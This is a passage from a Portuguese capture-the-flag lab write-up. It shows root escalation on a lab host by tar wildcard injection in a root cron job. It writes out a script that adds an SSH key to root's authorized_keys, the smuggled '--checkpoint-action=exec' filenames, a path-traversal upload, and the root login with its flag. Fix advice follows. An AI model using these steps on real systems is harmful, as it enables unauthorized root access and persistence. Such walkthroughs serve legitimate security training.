| `cat > shell.sh <<'EOF' ... EOF` | "Here-document": tudo entre as duas marcas `EOF` é escrito literalmente dentro do arquivo `shell.sh` (o `>` cria/sobrescreve o arquivo com a saída do `cat`) | Forma simples de criar um arquivo de script multilinha diretamente pelo terminal SSH, sem precisar de um editor de texto interativo |
| `<<'EOF'` (aspas simples ao redor de `EOF`) | Impede que o shell faça qualquer substituição de variável (como `$algo`) dentro do texto — trata tudo literalmente | Nosso script não usa variáveis, mas é boa prática sempre que o conteúdo não deve ser interpretado, evitando expansões acidentais |
| `#!/bin/sh` (dentro do shell.sh) | "Shebang" — informa ao sistema qual interpretador deve rodar o script quando ele for executado diretamente | Necessário para que `sh shell.sh` (chamado depois pelo tar) saiba interpretar corretamente, embora aqui estejamos chamando explicitamente com `sh` na frente, tornando o shebang redundante mas boa prática |
| `mkdir -p /root/.ssh` | Cria a pasta `/root/.ssh` caso ela ainda não exista (`-p` evita erro se já existir) | Garantia de que o destino existe antes de gravar `authorized_keys` nele — se o sistema nunca teve login SSH configurado para root, essa pasta pode não existir |
| `echo 'ssh-ed25519 ...' >> /root/.ssh/authorized_keys` | Adiciona (`>>`, acrescenta ao final, sem apagar o que já existir) a linha da nossa chave pública ao arquivo `authorized_keys` do root | `>>` em vez de `>` por segurança — preserva qualquer chave já autorizada, caso existisse (aqui não existia, mas é boa prática sempre usar `>>` neste tipo de arquivo) |
| `chmod 700 /root/.ssh` e `chmod 600 .../authorized_keys` | Ajustam as permissões da pasta e do arquivo exatamente como o SSH exige (pasta só acessível pelo dono, arquivo só legível/gravável pelo dono) | O daemon SSH **recusa** usar um `authorized_keys` cujas permissões sejam "abertas demais" (ex: gravável por outros) — sem este passo, mesmo com o conteúdo certo, o login falharia silenciosamente |
| `chmod +x shell.sh` | Marca o arquivo como executável | Necessário para que ele possa ser rodado como programa (embora estejamos invocando via `sh shell.sh` explicitamente, que não exigiria o bit executável — mantido por clareza e para permitir execução direta `./shell.sh` se necessário) |
| `touch -- '--checkpoint=1'` | Cria um arquivo **vazio** com o nome literal `--checkpoint=1` | Este é o primeiro "arquivo-gatilho" — seu conteúdo não importa, só o **nome** |
| `--` (antes do nome do arquivo, no comando `touch`) | Sinaliza ao `touch` "pare de interpretar o que vem a seguir como opções — trate tudo daqui para frente como nomes de arquivo" | **Crítico:** sem o `--`, o próprio `touch` tentaria interpretar `--checkpoint=1` como uma opção sua (que não existe) e retornaria erro, em vez de criar o arquivo com esse nome literal |
| `touch -- '--checkpoint-action=exec=sh shell.sh'` | Cria o segundo arquivo-gatilho, cujo nome completo (incluindo espaços) é a opção `--checkpoint-action` com o valor `exec=sh shell.sh` | Este nome de arquivo, quando lido pelo `tar` como argumento de linha de comando, instrui o tar a executar `sh shell.sh` a cada checkpoint atingido |
| Aspas simples `'...'` ao redor do nome nos dois `touch` | Impedem que o shell interprete `=`, espaços ou outros caracteres especiais dentro do nome como sintaxe do shell (o `=` sozinho não seria problema, mas o espaço dentro do segundo nome definitivamente seria interpretado como separador de argumentos sem as aspas) | Sem aspas, `touch --checkpoint-action=exec=sh shell.sh` (sem aspas) criaria **dois arquivos separados**: um chamado `--checkpoint-action=exec=sh` e outro chamado `shell.sh` (sobrescrevendo nosso script!) — as aspas mantêm o espaço como parte de um único nome de arquivo |
| `ls -la` | Lista o conteúdo da pasta para conferir visualmente que os arquivos foram criados com os nomes exatos esperados | Confirmação antes de esperar o cron rodar |

**Saída obtida:**

```
total 12
drwxr-xr-x. 3 alfredo alfredo  136 Jul 27 20:33 .
drwx------. 4 alfredo alfredo  127 Mar 28  2023 ..
-rw-r--r--. 1 alfredo alfredo  198 Mar 28  2023 app.py
-rw-rw-r--  1 alfredo alfredo    0 Jul 27 20:33 --checkpoint=1
-rw-rw-r--  1 alfredo alfredo    0 Jul 27 20:33 --checkpoint-action=exec=sh shell.sh
-rw-r--r--. 1 alfredo alfredo 2509 Mar 28  2023 main.py
drwxr-xr-x. 2 alfredo alfredo   32 Mar 28  2023 __pycache__
-rwxrwxr-x  1 alfredo alfredo  214 Jul 27 20:33 shell.sh
```

**O que observar:** os dois arquivos-gatilho aparecem com tamanho `0` (vazios — como esperado, o `touch` só cria o arquivo, não escreve conteúdo) e com os nomes **exatamente** iguais às opções do tar, espaço incluso no segundo nome. O `shell.sh` aparece com permissão de execução (`x` no dono/grupo) e 214 bytes, o conteúdo do nosso script.

Conteúdo integral do `shell.sh` gravado (confirmado por leitura posterior):

```sh
#!/bin/sh
mkdir -p /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIm6feZTVam510vqo3rM8WPaUf0X7vatmjZal3MoT5u1 pentest' >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
```

### 9.3 — Aguardando o cron disparar

**Objetivo:** o `crontab` (Fase 8) mostrou que o script roda `*/1 * * * *` — ou seja, dentro de no máximo 60 segundos, o `root` vai entrar nesta pasta e rodar `tar czf /tmp/flask.tar.gz *`. Quando o `*` expandir, ele vai incluir nossos dois arquivos-gatilho na lista de argumentos.

**O comando efetivamente executado pelo root (reconstituído a partir do script + expansão do glob, não digitado por nós — é o cron quem roda isto):**

```
tar czf /tmp/flask.tar.gz --checkpoint=1 '--checkpoint-action=exec=sh shell.sh' __pycache__ app.py main.py shell.sh
```

**O que observar nesta reconstrução:** a ordem alfabética do glob do shell coloca os nomes começados com `-` antes das letras (na tabela ASCII, `-` vem antes de letras minúsculas e maiúsculas), então os dois arquivos-gatilho aparecem primeiro na lista de argumentos — exatamente onde o `tar` espera encontrar suas opções, antes da lista de arquivos reais a compactar.

Verificação de que o cron ainda não havia processado (checagem feita segundos após criar os arquivos):

```bash
date; tar tzf /tmp/flask.tar.gz
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `date` | Mostra a data/hora atual do sistema alvo | Comparar com o timestamp do `.tar.gz` para saber se ele já foi regenerado desde que criamos os arquivos-gatilho |
| `tar tzf arquivo.tar.gz` | Lista (`t`) o conteúdo de um `.tar.gz` (`z` para descompressão gzip, `f` para especificar o arquivo) **sem extrair** | Forma rápida de espiar o que está dentro do backup mais recente, sem precisar descompactar de fato |

**Saída obtida (nesta verificação, antes do próximo ciclo do cron):**

```
Mon Jul 27 08:33:26 PM EDT 2026
app.py
main.py
__pycache__/
__pycache__/app.cpython-39.pyc
```

**O que observar:** o `.tar.gz` neste momento ainda continha só os arquivos "normais" — prova de que o cron **ainda não tinha rodado de novo** desde a criação dos gatilhos (o `tar` neste snapshot não processou nossos arquivos-gatilho ainda, logo essa cópia é anterior a eles). **Decisão:** aguardar o próximo minuto completo do cron e então testar diretamente o efeito esperado (login SSH como root), em vez de ficar checando o conteúdo do `.tar.gz` repetidamente.

---

## Fase 10 — Root confirmado e flag final

**Objetivo:** a partir do Kali do atacante (não mais pela sessão de alfredo), tentar autenticar via SSH como `root`, usando a **mesma** chave privada `id_ed25519_alfredo` — já que foi a chave pública correspondente que o `shell.sh` gravou em `/root/.ssh/authorized_keys`.

```bash
ssh -i /tmp/pentest-40/id_ed25519_alfredo -p 25022 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.147.249 "id"
```

Todos os parâmetros já foram explicados na Fase 7 — a única diferença é o usuário de destino, `root` em vez de `alfredo`.

**Saída obtida (após o cron disparar o payload, dentro do próximo minuto):**

```
Warning: Permanently added '[192.168.147.249]:25022' (ED25519) to the list of known hosts.
uid=0(root) gid=0(root) groups=0(root)
```

**O que observar:** `uid=0(root)` confirma acesso root completo, autenticado sem senha, via a mesma chave privada de `alfredo` — só que agora autorizada também para o usuário `root`, graças ao `shell.sh` executado pelo `tar` com privilégios de root.

**Decisão tomada com base nisso:** localizar e ler a flag final. Como já vimos na Fase 8 que a listagem padrão de `/root` não era acessível a `alfredo`, listamos agora com privilégio total.

```bash
ssh -i /tmp/pentest-40/id_ed25519_alfredo -p 25022 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.147.249 "ls -la /root; cat /root/proof.txt"
```

**Saída obtida:**

```
total 56
dr-xr-x---.  3 root root  210 Jul 27 20:26 .
dr-xr-xr-x. 17 root root  244 Mar 28  2023 ..
-rw-------.  1 root root  665 Jan 24  2023 anaconda-ks.cfg
-rw-------.  1 root root  260 Mar 28  2023 .bash_history
-rw-r--r--.  1 root root   18 Jan 28  2021 .bash_logout
-rw-r--r--.  1 root root  141 Jan 28  2021 .bash_profile
-rw-r--r--.  1 root root  429 Jan 28  2021 .bashrc
-rw-r--r--.  1 root root 9526 Jan 12  2023 build.sh
-rw-r--r--.  1 root root  100 Jan 28  2021 .cshrc
-rw-------   1 root root   20 Mar 28  2023 .lesshst
-rwx------.  1 root root   33 Jul 27 20:26 proof.txt
-rw-r--r--.  1 root root 4529 Mar 28  2023 run.sh
drwx------.  2 root root   61 Jul 27 20:34 .ssh
-rw-r--r--.  1 root root  129 Jan 28  2021 .tcshrc
24aca10d43df1ff0c6dfb7bbde2df9c8
```

**O que observar:** a listagem confirma o nome exato da flag (`proof.txt`, não o convencional `root.txt` — mais uma vez, seguindo o padrão deste vault de que labs OffSec costumam nomear flags como `local.txt`/`proof.txt`). O `.ssh` do root tem timestamp `Jul 27 20:34`, coincidindo com o momento em que nosso `shell.sh` rodou e criou a pasta.

**🚩 Flag de root (final):** `24aca10d43df1ff0c6dfb7bbde2df9c8`

---

## Alternativa visual com Burp Suite

Toda a interação com a API REST (Fases 4 a 6) foi feita via `curl`, mas o mesmo tráfego pode — e deveria, para fins de estudo — ser observado visualmente no Burp Suite, já que se trata inteiramente de tráfego HTTP interceptável.

> **Não executado nesta máquina — alternativa didática.** As instruções abaixo descrevem como reproduzir/estudar visualmente a mesma exploração no Burp Suite; nenhuma saída de Burp foi gerada ou capturada nesta sessão.

**Fluxo sugerido:**

1. Abrir o Burp Suite, garantir que o **Proxy** está ativo (por padrão, escutando em `127.0.0.1:8080`).
2. Configurar o Firefox do Kali para usar esse proxy (Configurações de Rede → Proxy Manual → HTTP Proxy `127.0.0.1` porta `8080`), ou usar o navegador embutido do Burp.
3. Navegar para `http://192.168.147.249:33414/help` — a requisição aparece na aba **Proxy → HTTP history**. Observar: método `GET`, ausência de qualquer cabeçalho de autenticação (`Authorization`, cookies de sessão) — confirmação visual de que o endpoint não exige autenticação.
4. Para reproduzir o upload (Fase 6), a forma mais didática é montar a requisição manualmente na aba **Repeater**: clique direito em qualquer requisição para o host `192.168.147.249:33414` → "Send to Repeater". Editar o corpo da requisição para o formato `multipart/form-data`, com duas partes:
   - Uma parte com `Content-Disposition: form-data; name="file"; filename="pubkey.txt"` seguida do conteúdo da chave pública.
   - Uma segunda parte com `Content-Disposition: form-data; name="filename"` seguida do texto `../home/alfredo/.ssh/authorized_keys` (sem aspas, sem escape — o corpo multipart é texto puro delimitado por boundary).
5. No **Inspector** do Burp (painel lateral do Repeater), é possível ver e editar cada parte do multipart de forma estruturada, sem precisar montar o boundary manualmente — útil para iniciantes entenderem a anatomia de uma requisição multipart antes de reproduzi-la via `curl`.
6. Indicadores de sucesso: resposta `200 OK` com corpo `{"message":"File successfully uploaded"}`. Indicadores de falha: `{"message":"No file part..."}`/`{"message":"No filename part..."}` (nome de campo errado) ou `{"message":"Allowed file types are..."}` (extensão do arquivo do campo `file` não está na whitelist — lembrando, da Fase 6.7, que é o nome do arquivo **local** que é validado, não o campo `filename`).
7. Árvore de troubleshooting (mudar uma variável por vez): se a resposta for "No file part", verificar se a parte multipart tem `name="file"` exatamente. Se for "No filename part", verificar se existe uma segunda parte de texto com `name="filename"`. Se for erro de extensão, verificar a extensão do `filename=` do **Content-Disposition da parte `file`** (não do campo de texto).

---

## Causa-raiz e correção de cada vulnerabilidade

| Vulnerabilidade | Causa raiz | Correção recomendada |
|---|---|---|
| Path traversal em `GET /file-list?dir=` | A API usa o valor de `dir` diretamente numa chamada de listagem de diretório (equivalente a `os.listdir(dir)`), sem validar que o caminho resultante está contido dentro de uma pasta permitida | Resolver o caminho absoluto (`os.path.realpath`) e verificar (`os.path.commonpath` ou equivalente) que ele começa com o diretório base permitido antes de listar; alternativamente, usar uma allowlist fixa de diretórios navegáveis |
| Path traversal em `POST /file-upload` (campo `filename`) | O valor de texto do campo `filename`, fornecido pelo cliente, é usado para montar o caminho final de gravação sem sanitização contra `../` | Nunca usar entrada do cliente diretamente como caminho de arquivo; gerar um nome de arquivo no servidor (ex: UUID) e, se for necessário preservar a extensão original, extraí-la do nome já validado — nunca de um campo de texto livre separado |
| Bypass da whitelist de extensão (validação do campo errado) | A checagem de extensão valida o nome original do arquivo enviado (`file.filename`, do multipart), mas o caminho de gravação real vem de outro campo (`filename`, de texto) que nunca é validado | Validar a extensão do **mesmo valor** que será usado para decidir o caminho final; idealmente, eliminar a dependência de qualquer nome fornecido pelo cliente na construção do caminho de destino |
| Tar wildcard injection / Bash Gobbling no cron root | O script `/usr/local/bin/backup-flask.sh` roda como root e executa `tar czf ... *` dentro de uma pasta que pertence a um usuário não-privilegiado (`alfredo`), permitindo que nomes de arquivo criados por esse usuário sejam interpretados como opções do `tar` | Nunca usar `tar` (ou qualquer comando sensível a `--opções`) com glob (`*`) apontando para uma pasta gravável por um usuário de privilégio inferior ao do processo que executa o comando; se for inevitável, usar `tar -- *` (o `--` impede que qualquer argumento seguinte seja tratado como opção) ou `tar -c -f arquivo.tar.gz ./*` combinado com `--` |
| Ausência de proteção root sobre a pasta processada pelo cron | `/home/alfredo/restapi` (pasta do código-fonte da aplicação) permanece gravável pelo usuário de baixo privilégio que a aplicação usa para rodar, mesmo sendo alvo de um processo automatizado com privilégio de root | Rodar o backup a partir de uma cópia somente-leitura para o usuário de baixo privilégio, ou rodar o script de backup com o mesmo usuário não-privilegiado da aplicação (nunca como root), respeitando o princípio do menor privilégio |

---

## Glossário

| Termo | Explicação |
|---|---|
| **VPN / tun0** | Rede Privada Virtual; `tun0` é o nome de interface de rede virtual criada pelo cliente OpenVPN, usada para acessar a rede isolada do laboratório |
| **nmap** | Ferramenta de varredura de rede usada para descobrir portas abertas e identificar serviços/versões |
| **NSE (Nmap Scripting Engine)** | Conjunto de scripts embutidos no nmap (ativados com `-sC`) que automatizam checagens extras, como testar login FTP anônimo |
| **Werkzeug** | Servidor HTTP de desenvolvimento embutido no framework Python Flask; presença dele no cabeçalho `Server` indica uma aplicação Flask rodando em modo não-produção |
| **API REST** | Interface de comunicação entre sistemas via HTTP, geralmente trocando dados em JSON, organizada em "rotas"/endpoints que representam recursos ou ações |
| **Endpoint / rota** | Um caminho específico de URL (ex: `/file-upload`) que a aplicação web reconhece e trata com lógica própria |
| **Querystring** | A parte de uma URL após o `?`, no formato `chave=valor`, usada para enviar parâmetros numa requisição GET (ex: `?dir=/tmp`) |
| **multipart/form-data** | Formato de corpo de requisição HTTP usado para enviar arquivos e campos de formulário juntos, dividindo o corpo em "partes" delimitadas |
| **Path traversal** | Classe de vulnerabilidade em que um caminho de arquivo fornecido pelo usuário (contendo `../`) permite acessar/gravar fora da pasta pretendida |
| **Whitelist (lista de permissão)** | Mecanismo de validação que só aceita valores explicitamente listados como permitidos (aqui, extensões de arquivo) |
| **Glob** | Padrão de expansão de nomes de arquivo feito pelo próprio shell antes de rodar um comando — `*` é o glob mais comum, expandindo para todos os arquivos do diretório atual |
| **Tar wildcard injection** | Técnica de escalação de privilégio em que nomes de arquivo maliciosos (começando com `--`) são incluídos na expansão de um glob usado por um comando `tar` privilegiado, fazendo o `tar` interpretá-los como opções de linha de comando |
| **Bash Gobbling** | Nome alternativo para a mesma técnica — descreve o shell "engolindo" nomes de arquivo e entregando-os como argumentos, contrabandeando opções maliciosas para dentro de um comando privilegiado |
| **checkpoint / checkpoint-action (tar)** | Opções legítimas do `tar` para relatar progresso (`--checkpoint`) e executar um comando arbitrário a cada checkpoint atingido (`--checkpoint-action=exec=...`) — abusadas nesta técnica |
| **Cron / crontab** | Sistema de agendamento de tarefas do Linux; `/etc/crontab` lista tarefas do sistema, incluindo sob qual usuário cada uma roda |
| **SUID** | Bit de permissão especial que faz um binário executar com o privilégio do **dono** do arquivo (não de quem o executa) — checado rotineiramente em busca de binários mal configurados |
| **authorized_keys** | Arquivo dentro de `~/.ssh/` que lista as chaves públicas SSH autorizadas a autenticar como aquele usuário, sem senha |
| **ed25519** | Um dos algoritmos de assinatura digital suportados pelo SSH para geração de pares de chave, considerado moderno e eficiente |
| **TTY (teletypewriter)** | Termo histórico para terminal interativo; alguns comandos (como `sudo` pedindo senha) exigem um TTY alocado para funcionar interativamente |
| **Decoy** | Serviço ou página deliberadamente irrelevante colocada num laboratório para simular ruído de reconhecimento real, sem ligação com a exploração pretendida |

---

## Checklist final — o que sempre observar

- [ ] Confirmar a interface de VPN (`tun0`) e o próprio IP antes de qualquer scan.
- [ ] Rodar o nmap em duas etapas: descoberta ampla de portas primeiro, detalhamento de versão depois, usando as portas reais (não variáveis) na segunda etapa.
- [ ] Para toda porta HTTP: checar cabeçalhos (`curl -sI`), fingerprint (`whatweb`) e arquivos sensíveis padrão antes de partir para força bruta de diretórios.
- [ ] Se a tecnologia é identificável mas não há CMS conhecido, ir direto a uma wordlist genérica de força bruta em vez de tentar adivinhar rotas manualmente.
- [ ] Ler toda documentação auto-descritiva de uma API (`/help`, `/info`, `/docs`) antes de tentar qualquer coisa às cegas.
- [ ] Em toda rota que aceite um caminho de arquivo/diretório como parâmetro, testar path traversal (`../`) sistematicamente.
- [ ] Em toda validação de upload, testar se a checagem de tipo/extensão está validando o mesmo dado que decide o destino final — checagens "corretas" no campo errado são um padrão de bug recorrente.
- [ ] Pós-shell: sempre checar `sudo -l` primeiro (mesmo que exija TTY — tentar mesmo assim), depois `/etc/crontab`, depois SUID.
- [ ] Toda vez que um processo privilegiado processar um glob (`*`) dentro de uma pasta gravável por um usuário de menor privilégio, considerar wildcard injection como vetor de privesc.
- [ ] Nunca considerar uma flag "encontrada" sem antes ter rodado o `ls`/`find` que revelou seu nome exato.

---

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Presente com tags, alvo, servico, cve, nivel, status |
| A | A2 Índice | ✅ | Presente logo após o frontmatter, com âncoras para todas as 17 seções |
| A | A3 Pré-requisitos | ✅ | Tabela de ferramentas + tabela de valores de sessão (IPs) |
| A | A4 "Como pensar" | ✅ | Diagrama de fluxo completo antes da Fase 1 |
| A | A5 Glossário | ✅ | 17 termos técnicos cobertos |
| A | A6 Checklist final | ✅ | Presente, 10 itens |
| A | A7 Causa-raiz + correção | ✅ | Tabela com 5 vulnerabilidades mapeadas |
| B | B1 Frases-gatilho sem suporte | ✅ | Todas as ocorrências de "decidimos"/"confirma"/"observar" têm comando+saída imediatamente acima |
| B | B2 Variáveis de shell no corpo | ✅ | Todos os IPs/portas são valores reais (192.168.147.249, 25022, 33414, 40080); apenas o caminho local `/tmp/pentest-40/` foi generalizado por ser específico do ambiente do operador, com nota nos pré-requisitos |
| B | B3 Saídas truncadas sem aviso | ✅ | A única truncagem (saída do feroxbuster) tem nota explícita |
| B | B4 Comandos sem tabela de parâmetros | ✅ | Todo comando novo tem tabela de parâmetros imediatamente abaixo |
| B | B5 Caminhos sem `ls`/descoberta anterior | ✅ | `local.txt` e `proof.txt` só são lidos após o `file-list`/`ls` que revelou sua existência |
| B | B6 Scripts externos sem conteúdo | ✅ | `shell.sh` e `backup-flask.sh` mostrados por completo |
| B | B7 Comandos destrutivos sem aviso inline | ✅ | Upload que sobrescreve `authorized_keys` e `StrictHostKeyChecking=no` têm ⚠️ inline |
| B | B8 Fontes externas sem URL | ✅ | Nenhuma fonte externa (GTFOBins/CVE) foi necessária nesta máquina — vulnerabilidade de lógica própria, não CVE catalogado |
| B | B9 Operadores de shell não explicados | ✅ | `\|`, `&&`, `;`, `>>`, `2>&1`, `$(...)`, `--` de `touch`, aspas simples/duplas, `<<'EOF'` todos explicados nas tabelas |
| B | B10 Payload remoto como comando local | ✅ | Fases 8, 9 e 10 rotulam explicitamente "Payload executado no alvo" e mostram o `ssh ... "comando"` de transporte |
| B | B11 Callbacks sem dado bruto antes | ✅ | N/A nesta máquina — não houve canal de callback/exfiltração fora de banda |
| B | B12 Artefatos sem ciclo de vida completo | ✅ | Chave SSH, `shell.sh` e arquivos-gatilho: máquina de criação, caminho, conteúdo, comando de criação e verificação todos mostrados |
| B | B13 Divergência objetivo/vetor final | ✅ | N/A — vetor único e linear, sem mudança de técnica no meio do caminho |
| B | B14 Valores ambientais sem origem | ✅ | IP do atacante (`ip addr show tun0`), portas (nmap), usuário (`file-list /home`) — todos com comando de origem mostrado antes do uso |
| C | C1/C2 Glossário completo | ✅ | Termos revisados contra o corpo do texto |
| D | D1 Ordem/linearidade | ✅ | Nenhuma seção referencia resultado de seção posterior |
| D | D2 Flag precedida por `ls`/`find` | ✅ | `local.txt` após `file-list` da Fase 5; `proof.txt` após `ls -la /root` da Fase 10 |
| D | D3 Ordem do transporte remoto | ✅ | Todo comando de transporte (upload, SSH) aparece antes do bloco que interpreta seu efeito |
| E | E1 "Objetivo:" em toda ferramenta nova | ✅ | nmap, curl, whatweb, feroxbuster, ssh-keygen, ssh, tar — todos com linha "Objetivo:" na primeira aparição |
| E | E2 Pré-requisitos cruzados com corpo | ✅ | Todas as ferramentas da tabela de pré-requisitos aparecem no corpo; nenhuma ferramenta do corpo ficou de fora da tabela |
| F | F1 Teste do leitor frio | ✅ | Cada fase indica em qual máquina/diretório o comando roda |
| F | F2 Teste de reprodução sequencial | ✅ | Chave SSH gerada antes de usada; arquivos-gatilho criados antes do cron ser aguardado; credenciais (chave) obtidas antes de usadas para login root |
| F | F3 Pensamento ofensivo | ✅ | Cada pivô tem sequência observação → restrição → pergunta ofensiva → hipótese → teste → decisão (ex: Fases 6.2, 6.6, 8, 9.1) |
| F | F4 Comandos explicados a nível de interpretação | ✅ | Cada camada (shell local → SSH → shell remoto → API → tar) é distinguida explicitamente |
| F | F5 Alternativa visual Burp | ✅ | Seção dedicada, com nota "Não executado nesta máquina — alternativa didática" |

